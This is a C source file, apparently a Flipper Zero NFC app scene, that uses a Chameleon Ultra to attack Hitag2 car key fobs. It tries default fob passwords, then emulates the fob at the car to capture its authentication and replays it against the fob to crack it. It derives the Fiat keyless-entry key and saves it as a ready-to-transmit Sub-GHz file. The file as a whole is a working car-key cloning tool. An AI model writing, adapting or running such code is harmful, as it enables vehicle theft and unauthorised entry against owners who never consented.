#include "../nfc_app_i.h"
#include "../helpers/chameleon_ble/chameleon_cmd.h"
#include "../helpers/chameleon_ble/chameleon_keyconvert.h"
#include <flipper_format/flipper_format.h>
#include <storage/storage.h>

// Fiat V1 record field layout. Mirrors lib/subghz/protocols/fiat_v1.c
// fiat_v1_fob_record_write(); duplicated here as plain strings because the NFC
// FAP is a separate binary across the SDK ABI and cannot link that firmware
// symbol. Keep the two in sync.
#define CU_FIAT_PRESET "FuriHalSubGhzPresetOok650Async"
#define CU_FIAT_FREQ   433920000UL
#define CU_FIAT_BIT    102U

// Fully-hands-off Hitag2 -> Fiat V1 key. No password is ever typed:
//   Phase 1 (standalone): the CU auto-reads the fob trying the known Hitag2
//     default passwords. Most default-config fobs dump their 8 pages here.
//   Phase 2 (guided crack): if every default is rejected, the CU emulates the
//     fob's UID at the car so the car's auth {nR}{aR} is captured, then replays
//     it against the real fob (malleability crack) to dump the pages key-agnostic.
// Either way the Fiat RKE key is derived on-device (pm3 key -> brev48) and saved
// as a ready-to-emulate Fiat V1 .sub. UNVERIFIED on car hardware.

// Known Hitag2 default/transport passwords, tried in order (big-endian on the wire).
static const uint8_t CU_HITAG2_DEFAULT_PWDS[][4] = {
    {0x00, 0x00, 0x00, 0x00}, // blank
    {0xFF, 0xFF, 0xFF, 0xFF}, // erased
    {0x4D, 0x49, 0x4B, 0x52}, // 'MIKR' - Hitag2 transport default
};
#define CU_HITAG2_DEFAULT_PWD_COUNT \
    (sizeof(CU_HITAG2_DEFAULT_PWDS) / sizeof(CU_HITAG2_DEFAULT_PWDS[0]))

typedef enum {
    ChameleonHitagStateSweep = 0, // auto password sweep
    ChameleonHitagStateShowKey, // key derived, Save offered
    ChameleonHitagStateCrackPrompt, // sweep failed, crack offered
    ChameleonHitagStateCracking, // emulating; waiting for car nonces
} ChameleonHitagState;

typedef enum {
    ChameleonHitagEventSweep = 0x2301, // run the blocking password sweep
    ChameleonHitagEventCrackSetup = 0x2302, // set CU to emulate + wait for nonces
    ChameleonHitagEventCrackPoll = 0x2303, // read nonces + run the crack
    // GuiButtonType* (small ints) also arrive here for the on-screen buttons.
} ChameleonHitagEvent;

static void
    nfc_scene_chameleon_hitag2_widget_cb(GuiButtonType result, InputType type, void* context) {
    NfcApp* nfc = context;
    if(type == InputTypeShort) view_dispatcher_send_custom_event(nfc->view_dispatcher, result);
}

static void cu_popup(NfcApp* nfc, const char* header, const char* text) {
    Popup* popup = nfc->popup;
    popup_reset(popup);
    popup_set_header(popup, header, 64, 22, AlignCenter, AlignCenter);
    popup_set_text(popup, text, 64, 42, AlignCenter, AlignCenter);
    view_dispatcher_switch_to_view(nfc->view_dispatcher, NfcViewPopup);
}

// Derive the Fiat key from 8 Hitag2 pages and show the result + Save button.
static void nfc_scene_chameleon_hitag2_show_key(NfcApp* nfc, const uint8_t pages[32]) {
    memcpy(nfc->chameleon_hitag2_pages, pages, 32);
    uint8_t key6[6], fiat[6];
    chameleon_hitag2_key_from_pages(pages, key6);
    chameleon_hitag2_brev48(key6, fiat);
    memcpy(nfc->chameleon_fiat_key, fiat, 6);
    nfc->chameleon_fiat_key_valid = true;

    FuriString* s = nfc->text_box_store;
    furi_string_reset(s);
    furi_string_cat_printf(
        s,
        "UID %02X%02X%02X%02X\n"
        "Fiat key %02X%02X%02X%02X%02X%02X\n"
        "UNVERIFIED until car test",
        pages[0], pages[1], pages[2], pages[3],
        fiat[0], fiat[1], fiat[2], fiat[3], fiat[4], fiat[5]);

    widget_reset(nfc->widget);
    widget_add_text_box_element(
        nfc->widget, 0, 0, 128, 40, AlignCenter, AlignTop, furi_string_get_cstr(s), true);
    widget_add_button_element(
        nfc->widget, GuiButtonTypeCenter, "Save .sub", nfc_scene_chameleon_hitag2_widget_cb, nfc);
    view_dispatcher_switch_to_view(nfc->view_dispatcher, NfcViewWidget);
}

// Phase 1: try every default password; keep the last-seen UID for Phase 2.
static void nfc_scene_chameleon_hitag2_sweep(NfcApp* nfc) {
    uint8_t resp[32];
    bool have_uid = false;

    // CU must be in reader mode to read a fob (it boots emulating, and a prior
    // crack attempt leaves it emulating). Let the reader field power up after
    // the switch, or the first read races an un-powered front-end.
    {
        uint16_t st = 0, rl = 0;
        uint8_t reader = 1;
        chameleon_ble_exchange(
            nfc->chameleon, CU_CMD_CHANGE_DEVICE_MODE, &reader, 1, &st, NULL, 0, &rl, 3000);
        furi_delay_ms(200);
    }

    for(size_t i = 0; i < CU_HITAG2_DEFAULT_PWD_COUNT; i++) {
        uint16_t st = 0, rl = 0;
        bool got = chameleon_ble_exchange(
            nfc->chameleon,
            CU_CMD_LF_HITAG2_READ,
            CU_HITAG2_DEFAULT_PWDS[i],
            4,
            &st,
            resp,
            sizeof(resp),
            &rl,
            4000);
        if(!got) {
            cu_popup(nfc, "No response", "Check CU connection");
            return;
        }
        if(st == CU_STATUS_LF_TAG_OK && rl >= 32) {
            nfc->chameleon_scratch_len = (uint16_t)ChameleonHitagStateShowKey;
            nfc_scene_chameleon_hitag2_show_key(nfc, resp);
            return;
        }
        if(st == CU_STATUS_LF_TAG_NO_FOUND && rl >= 6) {
            // fail payload: fail_stage(1) attempts(1) uid(4)
            nfc->chameleon_hitag2_pages[0] = resp[2];
            nfc->chameleon_hitag2_pages[1] = resp[3];
            nfc->chameleon_hitag2_pages[2] = resp[4];
            nfc->chameleon_hitag2_pages[3] = resp[5];
            have_uid = true;
        }
    }

    if(!have_uid) {
        cu_popup(nfc, "No fob", "Place a Hitag2 fob\non the CU antenna");
        return;
    }

    // Offer the guided crack.
    nfc->chameleon_scratch_len = (uint16_t)ChameleonHitagStateCrackPrompt;
    const uint8_t* u = nfc->chameleon_hitag2_pages;
    FuriString* s = nfc->text_box_store;
    furi_string_reset(s);
    furi_string_cat_printf(
        s,
        "UID %02X%02X%02X%02X\n"
        "Default pwd rejected.\n"
        "Crack: emulate at car,\ncapture its auth.",
        u[0], u[1], u[2], u[3]);
    widget_reset(nfc->widget);
    widget_add_text_box_element(
        nfc->widget, 0, 0, 128, 40, AlignCenter, AlignTop, furi_string_get_cstr(s), true);
    widget_add_button_element(
        nfc->widget, GuiButtonTypeCenter, "Start crack", nfc_scene_chameleon_hitag2_widget_cb, nfc);
    view_dispatcher_switch_to_view(nfc->view_dispatcher, NfcViewWidget);
}

// Phase 2a: load the UID into an emulated Hitag2 slot and switch to emulate mode.
static void nfc_scene_chameleon_hitag2_crack_setup(NfcApp* nfc) {
    uint16_t st = 0, rl = 0;
    uint8_t ok = 1;

    uint8_t slot = 0;
    uint8_t set_slot[1] = {slot};
    ok &= chameleon_ble_exchange(
              nfc->chameleon, CU_CMD_SET_ACTIVE_SLOT, set_slot, 1, &st, NULL, 0, &rl, 3000) &&
          st == CU_STATUS_SUCCESS;

    uint8_t tag_type[3] = {slot, (uint8_t)(CU_TAG_TYPE_HITAG2 >> 8), (uint8_t)CU_TAG_TYPE_HITAG2};
    ok &= chameleon_ble_exchange(
              nfc->chameleon, CU_CMD_SET_SLOT_TAG_TYPE, tag_type, 3, &st, NULL, 0, &rl, 3000) &&
          st == CU_STATUS_SUCCESS;

    // 8 pages (32 bytes): page0 = UID, rest left zero. The car authenticates on
    // the UID alone, so its {nR}{aR} is captured even though we cannot answer it.
    uint8_t emu[32] = {0};
    memcpy(emu, nfc->chameleon_hitag2_pages, 4);
    ok &= chameleon_ble_exchange(
              nfc->chameleon, CU_CMD_HITAG2_SET_EMU_ID, emu, 32, &st, NULL, 0, &rl, 3000) &&
          st == CU_STATUS_SUCCESS;

    uint8_t enable[3] = {slot, CU_TAG_SENSE_LF, 1};
    ok &= chameleon_ble_exchange(
              nfc->chameleon, CU_CMD_SET_SLOT_ENABLE, enable, 3, &st, NULL, 0, &rl, 3000) &&
          st == CU_STATUS_SUCCESS;

    uint8_t emulate[1] = {0}; // 0 = emulate
    ok &= chameleon_ble_exchange(
              nfc->chameleon, CU_CMD_CHANGE_DEVICE_MODE, emulate, 1, &st, NULL, 0, &rl, 3000) &&
          st == CU_STATUS_SUCCESS;

    // Clear any stale captured nonces (ignore status).
    chameleon_ble_exchange(
        nfc->chameleon, CU_CMD_HITAG2_CLEAR_NONCES, NULL, 0, &st, NULL, 0, &rl, 3000);

    if(!ok) {
        cu_popup(nfc, "Setup failed", "CU didn't accept\nemulation");
        nfc->chameleon_scratch_len = (uint16_t)ChameleonHitagStateCrackPrompt;
        return;
    }

    nfc->chameleon_scratch_len = (uint16_t)ChameleonHitagStateCracking;
    FuriString* s = nfc->text_box_store;
    furi_string_reset(s);
    furi_string_cat_printf(
        s,
        "Emulating at car.\n"
        "Hold CU to the coil,\ntrigger start/unlock,\nthen press below.");
    widget_reset(nfc->widget);
    widget_add_text_box_element(
        nfc->widget, 0, 0, 128, 40, AlignCenter, AlignTop, furi_string_get_cstr(s), true);
    widget_add_button_element(
        nfc->widget, GuiButtonTypeCenter, "Captured", nfc_scene_chameleon_hitag2_widget_cb, nfc);
    view_dispatcher_switch_to_view(nfc->view_dispatcher, NfcViewWidget);
}

// Switch the CU back to reader mode (best effort).
static void nfc_scene_chameleon_hitag2_reader_mode(NfcApp* nfc) {
    uint16_t st = 0, rl = 0;
    uint8_t reader[1] = {1}; // 1 = reader
    chameleon_ble_exchange(
        nfc->chameleon, CU_CMD_CHANGE_DEVICE_MODE, reader, 1, &st, NULL, 0, &rl, 3000);
}

// Phase 2b: read captured {nR}{aR}, then run the malleability crack on the fob.
static void nfc_scene_chameleon_hitag2_crack_poll(NfcApp* nfc) {
    uint8_t resp[64];
    uint16_t st = 0, rl = 0;
    bool got = chameleon_ble_exchange(
        nfc->chameleon, CU_CMD_HITAG2_GET_NONCES, NULL, 0, &st, resp, sizeof(resp), &rl, 4000);

    // resp: n(1) + n*8 {nR}{aR}
    if(!got || rl < 9 || resp[0] == 0) {
        cu_popup(nfc, "No capture yet", "Trigger the car\nagain, then retry");
        return; // stay in Cracking state; the "Captured" button retries
    }

    nfc_scene_chameleon_hitag2_reader_mode(nfc);
    cu_popup(nfc, "Cracking", "Replaying auth\nto the fob...");

    uint8_t pages[32];
    st = 0;
    rl = 0;
    bool cracked = chameleon_ble_exchange(
        nfc->chameleon, CU_CMD_LF_HITAG2_CRACK, &resp[1], 8, &st, pages, sizeof(pages), &rl, 8000);
    if(cracked && st == CU_STATUS_LF_TAG_OK && rl >= 32) {
        nfc->chameleon_scratch_len = (uint16_t)ChameleonHitagStateShowKey;
        nfc_scene_chameleon_hitag2_show_key(nfc, pages);
    } else {
        cu_popup(nfc, "Crack failed", "Place fob on CU,\nretry capture");
        nfc->chameleon_scratch_len = (uint16_t)ChameleonHitagStateCrackPrompt;
    }
}

static void nfc_scene_chameleon_hitag2_save(NfcApp* nfc) {
    uint8_t* p = nfc->chameleon_hitag2_pages;
    uint32_t uid = ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | p[3];

    FuriString* path = furi_string_alloc();
    furi_string_printf(path, "/ext/subghz/CU_Fiat_%08lX.sub", (unsigned long)uid);

    Storage* storage = furi_record_open(RECORD_STORAGE);
    storage_simply_remove(storage, furi_string_get_cstr(path)); // fresh file, no stale tail
    FlipperFormat* fff = flipper_format_file_alloc(storage);
    bool ok = flipper_format_file_open_always(fff, furi_string_get_cstr(path));
    if(ok) {
        const uint8_t* key = nfc->chameleon_fiat_key;
        flipper_format_write_header_cstr(fff, "Flipper SubGhz Key File", 1);
        uint32_t v32 = CU_FIAT_FREQ;
        flipper_format_write_uint32(fff, "Frequency", &v32, 1);
        flipper_format_write_string_cstr(fff, "Preset", CU_FIAT_PRESET);
        flipper_format_write_string_cstr(fff, "Protocol", "Fiat V1");
        v32 = CU_FIAT_BIT;
        flipper_format_write_uint32(fff, "Bit", &v32, 1);
        uint8_t keygen[8] = {
            (uint8_t)(uid >> 24), (uint8_t)(uid >> 16), (uint8_t)(uid >> 8), (uint8_t)uid, 0, 0, 0, 0};
        flipper_format_write_hex(fff, "Key", keygen, 8);
        v32 = uid;
        flipper_format_write_uint32(fff, "Serial", &v32, 1);
        v32 = 0x1;
        flipper_format_write_uint32(fff, "Btn", &v32, 1);
        v32 = 0;
        flipper_format_write_uint32(fff, "Cnt", &v32, 1);
        flipper_format_write_hex(fff, "Hitag2 Key", key, 6);
        v32 = 0;
        flipper_format_write_uint32(fff, "Hitag2 Epoch", &v32, 1);
    }
    flipper_format_free(fff);
    furi_record_close(RECORD_STORAGE);

    if(ok) {
        FuriString* msg = furi_string_alloc();
        furi_string_printf(msg, "CU_Fiat_%08lX.sub\nin Sub-GHz > Saved", (unsigned long)uid);
        cu_popup(nfc, "Saved", furi_string_get_cstr(msg));
        furi_string_free(msg);
    } else {
        cu_popup(nfc, "Save failed", "SD card?");
    }
    furi_string_free(path);
}

void nfc_scene_chameleon_hitag2_on_enter(void* context) {
    NfcApp* nfc = context;
    nfc->chameleon_fiat_key_valid = false;
    nfc->chameleon_scratch_len = (uint16_t)ChameleonHitagStateSweep;
    cu_popup(nfc, "Hitag2", "Reading fob (auto)...");
    view_dispatcher_send_custom_event(nfc->view_dispatcher, ChameleonHitagEventSweep);
}

bool nfc_scene_chameleon_hitag2_on_event(void* context, SceneManagerEvent event) {
    NfcApp* nfc = context;
    bool consumed = false;

    if(event.type == SceneManagerEventTypeCustom) {
        uint16_t state = nfc->chameleon_scratch_len;
        if(event.event == ChameleonHitagEventSweep) {
            nfc_scene_chameleon_hitag2_sweep(nfc);
            consumed = true;
        } else if(event.event == ChameleonHitagEventCrackSetup) {
            nfc_scene_chameleon_hitag2_crack_setup(nfc);
            consumed = true;
        } else if(event.event == ChameleonHitagEventCrackPoll) {
            nfc_scene_chameleon_hitag2_crack_poll(nfc);
            consumed = true;
        } else if(event.event == GuiButtonTypeCenter) {
            if(state == ChameleonHitagStateShowKey && nfc->chameleon_fiat_key_valid) {
                nfc_scene_chameleon_hitag2_save(nfc);
            } else if(state == ChameleonHitagStateCrackPrompt) {
                cu_popup(nfc, "Hitag2", "Setting up\nemulation...");
                view_dispatcher_send_custom_event(
                    nfc->view_dispatcher, ChameleonHitagEventCrackSetup);
            } else if(state == ChameleonHitagStateCracking) {
                view_dispatcher_send_custom_event(
                    nfc->view_dispatcher, ChameleonHitagEventCrackPoll);
            }
            consumed = true;
        }
    }
    return consumed;
}

void nfc_scene_chameleon_hitag2_on_exit(void* context) {
    NfcApp* nfc = context;
    // If we bailed mid-crack the CU is still emulating; put it back to reader.
    if(nfc->chameleon_scratch_len == (uint16_t)ChameleonHitagStateCracking) {
        nfc_scene_chameleon_hitag2_reader_mode(nfc);
    }
    widget_reset(nfc->widget);
    popup_reset(nfc->popup);
}
